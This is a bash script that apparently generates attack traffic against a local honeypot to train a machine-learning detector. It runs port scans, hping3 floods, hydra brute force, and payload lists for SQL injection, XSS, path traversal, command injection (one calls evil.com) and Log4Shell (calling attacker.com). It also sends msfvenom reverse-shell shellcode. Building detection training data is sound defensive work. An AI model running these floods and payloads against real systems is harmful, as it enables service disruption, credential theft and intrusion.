#!/bin/bash
# ==============================================================================
# Honeypot ML Training Traffic Generator — Advanced Edition
# Purpose: Generate mathematically distinct behavioral signatures across all
#          12 detection rule categories for Random Forest ML training.
# Target:  Localhost honeypot only (127.0.0.1 hardcoded as safety default)
# Usage:   ./training_attacks.sh [target_ip] [iterations]
# Example: ./training_attacks.sh 127.0.0.1 5
#
# SAFETY:  This script is designed exclusively for localhost/lab use.
#          Never run against systems you do not own.
# ==============================================================================

TARGET=${1:-127.0.0.1}
ITERATIONS=${2:-1}
HP_PORT=${3:-8080}        # Your honeypot's HTTP port
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
LOG_FILE="/tmp/hp_training_${TIMESTAMP}.log"

# ── Colour codes ───────────────────────────────────────────────────────────────
RED='\033[0;31m'; YELLOW='\033[1;33m'; GREEN='\033[0;32m'
CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

log()  { echo -e "${CYAN}[$(date +%H:%M:%S)]${NC} $*" | tee -a "$LOG_FILE"; }
ok()   { echo -e "${GREEN}[✔]${NC} $*" | tee -a "$LOG_FILE"; }
warn() { echo -e "${YELLOW}[!]${NC} $*" | tee -a "$LOG_FILE"; }
hdr()  { echo -e "\n${BOLD}${RED}╔══ $* ══╗${NC}" | tee -a "$LOG_FILE"; }

# ── Verify tooling ─────────────────────────────────────────────────────────────
check_deps() {
    local missing=0
    for tool in nmap masscan hping3 curl hydra nc msfvenom; do
        if ! command -v "$tool" &>/dev/null; then
            warn "Missing: $tool"
            missing=$((missing+1))
        fi
    done
    [[ $missing -gt 0 ]] && warn "$missing tool(s) missing — relevant sections may be skipped."
}

# ── Background job tracker ─────────────────────────────────────────────────────
BG_PIDS=()
bg_kill_all() {
    for pid in "${BG_PIDS[@]}"; do
        kill -9 "$pid" 2>/dev/null
    done
    BG_PIDS=()
}
trap bg_kill_all EXIT INT TERM

timed_bg() {
    # timed_bg <seconds> <cmd...>
    local duration=$1; shift
    "$@" &>/dev/null &
    local pid=$!
    BG_PIDS+=("$pid")
    sleep "$duration"
    kill -9 "$pid" 2>/dev/null
    BG_PIDS=("${BG_PIDS[@]/$pid}")
}

# ==============================================================================
# 1. PORT SCANNING — varied scan types for feature diversity
# ==============================================================================
behavior_port_scan() {
    hdr "1/12 — PORT_SCAN"

    log "TCP SYN stealth scan (full port range)..."
    nmap -sS -p- -T4 --min-rate 2000 --open "$TARGET" &>/dev/null

    log "UDP top-1000 ports scan..."
    nmap -sU --top-ports 1000 -T4 "$TARGET" &>/dev/null

    log "NULL / FIN / XMAS evasion scans..."
    nmap -sN -p 22,80,443,3306,5432,6379,8080 "$TARGET" &>/dev/null
    nmap -sF -p 22,80,443,3306,5432,6379,8080 "$TARGET" &>/dev/null
    nmap -sX -p 22,80,443,3306,5432,6379,8080 "$TARGET" &>/dev/null

    log "ACK scan (firewall rule mapping)..."
    nmap -sA -p 1-1024 "$TARGET" &>/dev/null

    log "Window scan..."
    nmap -sW -p 1-1024 "$TARGET" &>/dev/null

    log "Masscan volumetric sweep (10k pps)..."
    masscan -p1-65535 "$TARGET" --rate=10000 --wait=2 &>/dev/null

    log "Masscan targeted service ports at 50k pps..."
    masscan -p21,22,23,25,53,80,110,143,443,445,3306,5432,6379,27017 \
            "$TARGET" --rate=50000 --wait=2 &>/dev/null

    ok "PORT_SCAN complete"
}

# ==============================================================================
# 2. SYN / FLOOD ATTACKS — TCP, UDP, ICMP, fragmented
# ==============================================================================
behavior_flood() {
    hdr "2/12 — FLOOD_ATTACK"

    log "SYN flood on port 80 (5s)..."
    timed_bg 5 hping3 -S -p 80 --flood --rand-source "$TARGET"

    log "SYN flood on port 443 (5s)..."
    timed_bg 5 hping3 -S -p 443 --flood --rand-source "$TARGET"

    log "UDP flood on port 53 (5s)..."
    timed_bg 5 hping3 --udp -p 53 --flood "$TARGET"

    log "ICMP flood (5s)..."
    timed_bg 5 hping3 --icmp --flood "$TARGET"

    log "ACK flood on port 80 (5s)..."
    timed_bg 5 hping3 -A -p 80 --flood "$TARGET"

    log "Fragmented packet flood (5s)..."
    timed_bg 5 hping3 -S -p 80 -f --flood "$TARGET"

    log "Slow-rate TCP SYN (distinct low-volume signature)..."
    for i in $(seq 1 30); do
        hping3 -S -p $((RANDOM % 65535)) -c 1 "$TARGET" &>/dev/null
        sleep 0.1
    done

    ok "FLOOD_ATTACK complete"
}

# ==============================================================================
# 3. BRUTE FORCE — SSH, FTP, HTTP Basic, varied user lists
# ==============================================================================
behavior_brute_force() {
    hdr "3/12 — BRUTE_FORCE"

    # Build micro wordlists so Hydra generates real traffic without hanging
    local PASS_LIST="/tmp/hp_passes_$$.txt"
    local USER_LIST="/tmp/hp_users_$$.txt"
    printf 'admin\nroot\nguest\ntest\noperator\npi\nubuntu\nkali\n' > "$USER_LIST"
    printf 'password\n123456\nadmin\nroot\ntoor\nletmein\npassword1\nqwerty\n'  > "$PASS_LIST"
    printf 'welcome\nchangeme\ndefault\nmaster\nalpine\npassword123\n'          >> "$PASS_LIST"

    log "SSH brute-force (multi-user, 4 tasks)..."
    hydra -L "$USER_LIST" -P "$PASS_LIST" \
          ssh://"$TARGET" -t 4 -I -e nsr &>/dev/null || true

    log "FTP brute-force..."
    hydra -L "$USER_LIST" -P "$PASS_LIST" \
          ftp://"$TARGET" -t 4 -I -e nsr &>/dev/null || true

    log "HTTP-POST login brute-force..."
    hydra -L "$USER_LIST" -P "$PASS_LIST" \
          http-post-form://"$TARGET:$HP_PORT/login:username=^USER^&password=^PASS^:F=Invalid" \
          -t 8 -I &>/dev/null || true

    log "HTTP Basic Auth brute-force..."
    hydra -L "$USER_LIST" -P "$PASS_LIST" \
          http-get://"$TARGET:$HP_PORT" -t 8 -I &>/dev/null || true

    log "Telnet brute-force attempt..."
    hydra -l root -P "$PASS_LIST" \
          telnet://"$TARGET" -t 4 -I &>/dev/null || true

    # Raw nc-based repeated login simulation (produces distinct packet cadence)
    log "nc-simulated credential stuffing (50 attempts)..."
    for i in $(seq 1 50); do
        printf "USER admin\r\nPASS pass%d\r\nQUIT\r\n" "$i" \
            | nc -w 1 "$TARGET" "$HP_PORT" &>/dev/null
    done

    rm -f "$PASS_LIST" "$USER_LIST"
    ok "BRUTE_FORCE complete"
}

# ==============================================================================
# 4. SQL INJECTION — GET / POST / Cookie / Header vectors
# ==============================================================================
behavior_sqli() {
    hdr "4/12 — SQL_INJECTION"

    local BASE="http://$TARGET:$HP_PORT"
    declare -a PAYLOADS=(
        "1' OR '1'='1"
        "1' OR '1'='1' --"
        "' OR 1=1 --"
        "admin'--"
        "1; DROP TABLE users--"
        "1 UNION SELECT null,username,password FROM users--"
        "1 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables--"
        "1' AND SLEEP(5)--"
        "1; WAITFOR DELAY '0:0:5'--"
        "' OR SUBSTRING(password,1,1)='a'--"
        "1' ORDER BY 10--"
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
        "%27%20OR%20%271%27%3D%271"
        "1/**/OR/**/1=1"
        "1' /*!UNION*/ /*!SELECT*/ null,null,null--"
    )

    log "GET parameter injection (${#PAYLOADS[@]} payloads)..."
    for payload in "${PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?id=${payload}" &>/dev/null
        curl -s -m 3 "$BASE/?user=${payload}" &>/dev/null
        curl -s -m 3 "$BASE/search?q=${payload}" &>/dev/null
    done

    log "POST body injection..."
    for payload in "${PAYLOADS[@]}"; do
        curl -s -m 3 -X POST "$BASE/login" \
             -d "username=${payload}&password=test" &>/dev/null
    done

    log "Cookie injection..."
    for payload in "${PAYLOADS[@]:0:5}"; do
        curl -s -m 3 -H "Cookie: session=${payload}" "$BASE/" &>/dev/null
    done

    log "HTTP header injection (User-Agent / Referer / X-Forwarded-For)..."
    curl -s -m 3 -H "User-Agent: ' OR 1=1--"      "$BASE/" &>/dev/null
    curl -s -m 3 -H "Referer: ' OR 1=1--"          "$BASE/" &>/dev/null
    curl -s -m 3 -H "X-Forwarded-For: ' OR 1=1--"  "$BASE/" &>/dev/null

    ok "SQL_INJECTION complete"
}

# ==============================================================================
# 5. XSS — Reflected, DOM, polyglot, encoded variants
# ==============================================================================
behavior_xss() {
    hdr "5/12 — XSS_ATTACK"

    local BASE="http://$TARGET:$HP_PORT"
    declare -a XSS_PAYLOADS=(
        "<script>alert(1)</script>"
        "<img src=x onerror=alert(document.cookie)>"
        "<svg onload=alert(1)>"
        "<body onload=alert(1)>"
        "javascript:alert(1)"
        "<iframe src=javascript:alert(1)>"
        "'\"><script>alert(String.fromCharCode(88,83,83))</script>"
        "<scr<script>ipt>alert(1)</scr</script>ipt>"
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E"
        "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;"
        "<details open ontoggle=alert(1)>"
        "<input autofocus onfocus=alert(1)>"
        "--><script>alert(1)</script>"
        "</textarea><script>alert(1)</script>"
        "<math><mi xlink:href=\"data:x,<script>alert(1)</script>\"></mi></math>"
    )

    log "Reflected XSS in GET params (${#XSS_PAYLOADS[@]} payloads)..."
    for payload in "${XSS_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?search=${payload}"   &>/dev/null
        curl -s -m 3 "$BASE/?q=${payload}"         &>/dev/null
        curl -s -m 3 "$BASE/?name=${payload}"      &>/dev/null
        curl -s -m 3 "$BASE/?comment=${payload}"   &>/dev/null
    done

    log "POST-body XSS..."
    for payload in "${XSS_PAYLOADS[@]:0:6}"; do
        curl -s -m 3 -X POST "$BASE/comment" \
             -d "body=${payload}&author=test" &>/dev/null
    done

    log "Header-based XSS..."
    curl -s -m 3 -H "Referer: <script>alert(1)</script>" "$BASE/" &>/dev/null
    curl -s -m 3 -H "X-Forwarded-Host: <script>alert(1)</script>" "$BASE/" &>/dev/null

    ok "XSS_ATTACK complete"
}

# ==============================================================================
# 6. PATH TRAVERSAL — Unix + Windows, encoded, null-byte
# ==============================================================================
behavior_path_traversal() {
    hdr "6/12 — PATH_TRAVERSAL"

    local BASE="http://$TARGET:$HP_PORT"
    declare -a PT_PAYLOADS=(
        "../../../../etc/passwd"
        "../../../../etc/shadow"
        "../../../../etc/hosts"
        "../../../../proc/self/environ"
        "../../../../var/log/auth.log"
        "..%2F..%2F..%2F..%2Fetc%2Fpasswd"
        "..%252F..%252F..%252Fetc%252Fpasswd"
        "....//....//....//etc/passwd"
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        "..\\..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts"
        "..%5C..%5C..%5CWindows%5Csystem.ini"
        "../../../../etc/passwd%00.jpg"
        "../../../../etc/passwd%00"
        "/var/www/../../etc/passwd"
        "php://filter/convert.base64-encode/resource=../../../../etc/passwd"
    )

    log "Path traversal in file/page params (${#PT_PAYLOADS[@]} payloads)..."
    for payload in "${PT_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?file=${payload}"   &>/dev/null
        curl -s -m 3 "$BASE/?page=${payload}"   &>/dev/null
        curl -s -m 3 "$BASE/?path=${payload}"   &>/dev/null
        curl -s -m 3 "$BASE/?doc=${payload}"    &>/dev/null
        curl -s -m 3 "$BASE/download?f=${payload}" &>/dev/null
    done

    ok "PATH_TRAVERSAL complete"
}

# ==============================================================================
# 7. COMMAND INJECTION — semicolon, pipe, backtick, $() variants
# ==============================================================================
behavior_cmd_injection() {
    hdr "7/12 — COMMAND_INJECTION"

    local BASE="http://$TARGET:$HP_PORT"
    declare -a CMD_PAYLOADS=(
        "; cat /etc/passwd"
        "| whoami"
        "\`id\`"
        "\$(id)"
        "; id; echo"
        "& whoami &"
        "| cat /etc/shadow |"
        "; ls -la /"
        "\$(cat /etc/passwd)"
        "%3B%20cat%20/etc/passwd"
        "; curl http://evil.com/\$(id)"
        "| nslookup evil.com"
        "; ping -c 1 127.0.0.1"
        "\n/bin/sh\n"
        "1; exec 5<>/dev/tcp/127.0.0.1/9999"
    )

    log "Command injection in URL params (${#CMD_PAYLOADS[@]} payloads)..."
    for payload in "${CMD_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?ping=${payload}"    &>/dev/null
        curl -s -m 3 "$BASE/?ip=${payload}"      &>/dev/null
        curl -s -m 3 "$BASE/?host=${payload}"    &>/dev/null
        curl -s -m 3 "$BASE/?cmd=${payload}"     &>/dev/null
        curl -s -m 3 "$BASE/?exec=${payload}"    &>/dev/null
    done

    log "POST command injection..."
    for payload in "${CMD_PAYLOADS[@]:0:5}"; do
        curl -s -m 3 -X POST "$BASE/ping" \
             -d "target=${payload}" &>/dev/null
    done

    ok "COMMAND_INJECTION complete"
}

# ==============================================================================
# 8. LOG4J RCE — JNDI in headers, params, body (CVE-2021-44228 variants)
# ==============================================================================
behavior_log4j() {
    hdr "8/12 — LOG4J_RCE"

    local BASE="http://$TARGET:$HP_PORT"
    declare -a LOG4J_PAYLOADS=(
        '${jndi:ldap://attacker.com/a}'
        '${jndi:rmi://10.0.0.5:1099/exploit}'
        '${jndi:dns://attacker.com/a}'
        '${jndi:ldaps://attacker.com/a}'
        '${jndi:iiop://attacker.com/a}'
        '${${lower:j}ndi:ldap://attacker.com/a}'
        '${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.com/a}'
        '${${upper:j}ndi:ldap://attacker.com/a}'
        '${j${::-n}di:ldap://attacker.com/a}'
        '${jn${lower:d}i:ldap://attacker.com/a}'
        '${${env:NaN:-j}ndi${env:NaN:-:}ldap://attacker.com/a}'
        '%24%7Bjndi%3Aldap%3A%2F%2Fattacker.com%2Fa%7D'
    )

    declare -a HEADERS=(
        "User-Agent"
        "X-Forwarded-For"
        "X-Api-Version"
        "X-Originating-IP"
        "Referer"
        "X-Remote-IP"
        "X-Remote-Addr"
        "CF-Connecting_IP"
        "True-Client-IP"
        "Accept"
        "Authorization"
        "X-Request-ID"
    )

    log "Log4J injection across ${#HEADERS[@]} headers × ${#LOG4J_PAYLOADS[@]} payloads..."
    for payload in "${LOG4J_PAYLOADS[@]}"; do
        for header in "${HEADERS[@]}"; do
            curl -s -m 3 -H "${header}: ${payload}" "$BASE/" &>/dev/null
        done
    done

    log "Log4J in GET/POST params..."
    for payload in "${LOG4J_PAYLOADS[@]}"; do
        curl -s -m 3 "$BASE/?q=${payload}"      &>/dev/null
        curl -s -m 3 "$BASE/?user=${payload}"   &>/dev/null
        curl -s -m 3 -X POST "$BASE/api/login" \
             --data "{\"username\":\"${payload}\"}" \
             -H "Content-Type: application/json" &>/dev/null
    done

    ok "LOG4J_RCE complete"
}

# ==============================================================================
# 9. TOOL FINGERPRINTING — Nmap scripts, version probes, OS detect
# ==============================================================================
behavior_tool_fingerprint() {
    hdr "9/12 — ATTACK_TOOL_FINGERPRINT"

    log "Nmap version + script scan (broad NSE)..."
    nmap -sV -sC -O --version-intensity 9 \
         -p 21,22,23,25,53,80,110,143,443,445,3306,5432,6379,8080,27017 \
         "$TARGET" &>/dev/null

    log "Nmap vuln scripts..."
    nmap --script=vuln -p 80,443,8080 "$TARGET" &>/dev/null

    log "Nmap http-enum, http-methods, http-title..."
    nmap --script=http-enum,http-methods,http-title,http-headers \
         -p 80,8080,443 "$TARGET" &>/dev/null

    log "Nmap brute scripts (ssh, ftp, http)..."
    nmap --script=ssh-brute,ftp-brute -p 22,21 \
         --script-args brute.firstonly=true "$TARGET" &>/dev/null

    log "Nmap aggression level 5 (all probes)..."
    nmap -A -T4 "$TARGET" &>/dev/null

    log "Nmap decoy scan (distinct packet fingerprint)..."
    nmap -D RND:5 -sS -p 80,443,8080 "$TARGET" &>/dev/null

    log "Masscan with custom banner-grab probes..."
    masscan -p 80,22,21,443,8080 "$TARGET" --rate=1000 \
            --banners --wait=3 &>/dev/null || true

    ok "ATTACK_TOOL_FINGERPRINT complete"
}

# ==============================================================================
# 10. BENIGN BOT / CRAWLER — legitimate-looking UA, sitemap, robots
# ==============================================================================
behavior_benign_bot() {
    hdr "10/12 — BENIGN_BOT_CRAWLER"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a BOT_UAS=(
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
        "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)"
        "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)"
        "Mozilla/5.0 (compatible; DuckDuckBot/1.0; +https://duckduckgo.com/duckduckbot)"
        "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)"
        "Twitterbot/1.0"
        "LinkedInBot/1.0 (compatible; Mozilla/5.0)"
        "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)"
        "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)"
        "Mozilla/5.0 (compatible; SemrushBot/7; +http://www.semrush.com/bot.html)"
    )

    declare -a BOT_PATHS=(
        "/" "/robots.txt" "/sitemap.xml" "/sitemap_index.xml"
        "/favicon.ico" "/.well-known/security.txt"
        "/about" "/contact" "/index.html" "/index.php"
        "/wp-login.php" "/wp-json/wp/v2/posts" "/api/v1/health"
        "/feed" "/rss" "/atom.xml"
    )

    log "Crawling ${#BOT_PATHS[@]} paths × ${#BOT_UAS[@]} bot UAs..."
    for ua in "${BOT_UAS[@]}"; do
        for path in "${BOT_PATHS[@]}"; do
            curl -s -m 3 -A "$ua" "$BASE$path" &>/dev/null
        done
        sleep 0.2   # Polite crawl cadence — distinct from attack traffic
    done

    log "Recursive spider with wget..."
    wget -q -r --spider --no-check-certificate \
         -e robots=off --wait=0.1 \
         "$BASE" &>/dev/null || true

    ok "BENIGN_BOT_CRAWLER complete"
}

# ==============================================================================
# 11. BANNER GRABBING — nc probes across protocols
# ==============================================================================
behavior_banner_grab() {
    hdr "11/12 — BANNER_GRAB"

    declare -a GRAB_PROBES=(
        # Format: "port|probe_string|label"
        "22|\n|SSH"
        "21|USER anonymous\r\n|FTP"
        "25|EHLO test.local\r\n|SMTP"
        "110|USER test\r\n|POP3"
        "143|A001 CAPABILITY\r\n|IMAP"
        "80|HEAD / HTTP/1.0\r\n\r\n|HTTP"
        "8080|HEAD / HTTP/1.0\r\n\r\n|HTTP_ALT"
        "443|HEAD / HTTP/1.0\r\n\r\n|HTTPS"
        "3306|\n|MySQL"
        "5432|\n|PostgreSQL"
        "6379|INFO\r\n|Redis"
        "27017|\n|MongoDB"
        "23|\n|Telnet"
        "445|\n|SMB"
    )

    log "Banner grabbing ${#GRAB_PROBES[@]} services via nc..."
    for entry in "${GRAB_PROBES[@]}"; do
        IFS='|' read -r port probe label <<< "$entry"
        (printf "%b" "$probe" | nc -w 2 "$TARGET" "$port") &>/dev/null &
    done
    wait

    log "HTTP OPTIONS / TRACE (method fingerprinting)..."
    printf "OPTIONS * HTTP/1.1\r\nHost: %s\r\n\r\n" "$TARGET" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
    printf "TRACE / HTTP/1.1\r\nHost: %s\r\n\r\n" "$TARGET" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null

    log "Nmap --script=banner across common ports..."
    nmap --script=banner -p 21,22,25,80,110,143,443,8080,3306 \
         "$TARGET" &>/dev/null

    log "hping3 TCP probe with payload (grab response)..."
    hping3 -S -p 80 -c 5 "$TARGET" &>/dev/null

    ok "BANNER_GRAB complete"
}

# ==============================================================================
# 12. PAYLOAD ENTROPY ANOMALY — random bytes, b64 blobs, msfvenom shellcode
# ==============================================================================
behavior_payload_entropy() {
    hdr "12/12 — PAYLOAD_ENTROPY_ANOMALY"

    local BASE="http://$TARGET:$HP_PORT"

    log "Raw urandom chunks → nc (multiple sizes)..."
    for size in 256 512 1024 2048 4096; do
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" 22       &>/dev/null
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" 21       &>/dev/null
    done

    log "High-entropy base64-encoded payloads via curl..."
    for i in $(seq 1 10); do
        BLOB=$(head -c 512 /dev/urandom | base64 -w 0)
        curl -s -m 3 -X POST "$BASE/upload" \
             -d "data=${BLOB}" &>/dev/null
        curl -s -m 3 "$BASE/?blob=${BLOB:0:200}" &>/dev/null
    done

    log "msfvenom shellcode payloads (Linux x64 reverse_tcp, no-stage)..."
    # Generate but don't execute — sends the bytes as HTTP body only
    if command -v msfvenom &>/dev/null; then
        PAYLOAD_FILE="/tmp/hp_payload_$$.bin"
        msfvenom -p linux/x64/shell_reverse_tcp \
                 LHOST=127.0.0.1 LPORT=4444 \
                 -f raw -o "$PAYLOAD_FILE" &>/dev/null && \
        curl -s -m 3 -X POST "$BASE/upload" \
             --data-binary @"$PAYLOAD_FILE" \
             -H "Content-Type: application/octet-stream" &>/dev/null
        rm -f "$PAYLOAD_FILE"

        # Windows PE format (high-entropy binary blob)
        msfvenom -p windows/x64/meterpreter/reverse_tcp \
                 LHOST=127.0.0.1 LPORT=4444 \
                 -f raw -o "$PAYLOAD_FILE" &>/dev/null && \
        curl -s -m 3 -X POST "$BASE/upload" \
             --data-binary @"$PAYLOAD_FILE" \
             -H "Content-Type: application/octet-stream" &>/dev/null
        rm -f "$PAYLOAD_FILE"
    fi

    log "Polyglot / mixed-encoding noise strings..."
    declare -a NOISE=(
        "$(python3 -c "import os; print(os.urandom(200).hex())" 2>/dev/null || \
            head -c 200 /dev/urandom | xxd -p | tr -d '\n')"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"  # Pattern flood
        "$(printf '%0.s\xff\xfe\x00\x01' {1..50})"                  # Non-UTF8 bytes
    )
    for blob in "${NOISE[@]}"; do
        printf "%s" "$blob" | nc -w 1 "$TARGET" "$HP_PORT" &>/dev/null
    done

    ok "PAYLOAD_ENTROPY_ANOMALY complete"
}

# ==============================================================================
# MAIN LOOP
# ==============================================================================
main() {
    echo -e "${BOLD}"
    echo "╔══════════════════════════════════════════════════════════════╗"
    echo "║   Honeypot ML Training Traffic Generator — Advanced v2.0    ║"
    echo "╠══════════════════════════════════════════════════════════════╣"
    printf "║  Target     : %-47s ║\n" "$TARGET"
    printf "║  HP Port    : %-47s ║\n" "$HP_PORT"
    printf "║  Iterations : %-47s ║\n" "$ITERATIONS"
    printf "║  Log file   : %-47s ║\n" "$LOG_FILE"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"

    # Safety guard — refuse to run against non-loopback addresses
    if [[ "$TARGET" != "127.0.0.1" && "$TARGET" != "localhost" && \
          "$TARGET" != "::1" ]]; then
        warn "Non-loopback target detected: $TARGET"
        read -r -p "Are you sure you own this host and have permission? [yes/NO] " CONFIRM
        [[ "$CONFIRM" != "yes" ]] && { echo "Aborted."; exit 1; }
    fi

    check_deps

    for iter in $(seq 1 "$ITERATIONS"); do
        echo -e "\n${BOLD}${YELLOW}━━━ ITERATION $iter / $ITERATIONS ━━━${NC}\n"

        behavior_port_scan
        behavior_flood
        behavior_brute_force
        behavior_sqli
        behavior_xss
        behavior_path_traversal
        behavior_cmd_injection
        behavior_log4j
        behavior_tool_fingerprint
        behavior_benign_bot
        behavior_banner_grab
        behavior_payload_entropy

        echo -e "\n${GREEN}✔ Iteration $iter complete.${NC}\n"
        [[ "$iter" -lt "$ITERATIONS" ]] && sleep 2
    done

    echo -e "\n${BOLD}${GREEN}"
    echo "╔══════════════════════════════════════════════════════════════╗"
    echo "║              All 12 behaviors generated.                     ║"
    echo "║  Honeypot DB should now contain rich, distinct signatures.  ║"
    echo "║  Wait 5 min idle time for your honeypot's ML auto-train.    ║"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
    log "Full run complete. Log saved to $LOG_FILE"
}

main "$@"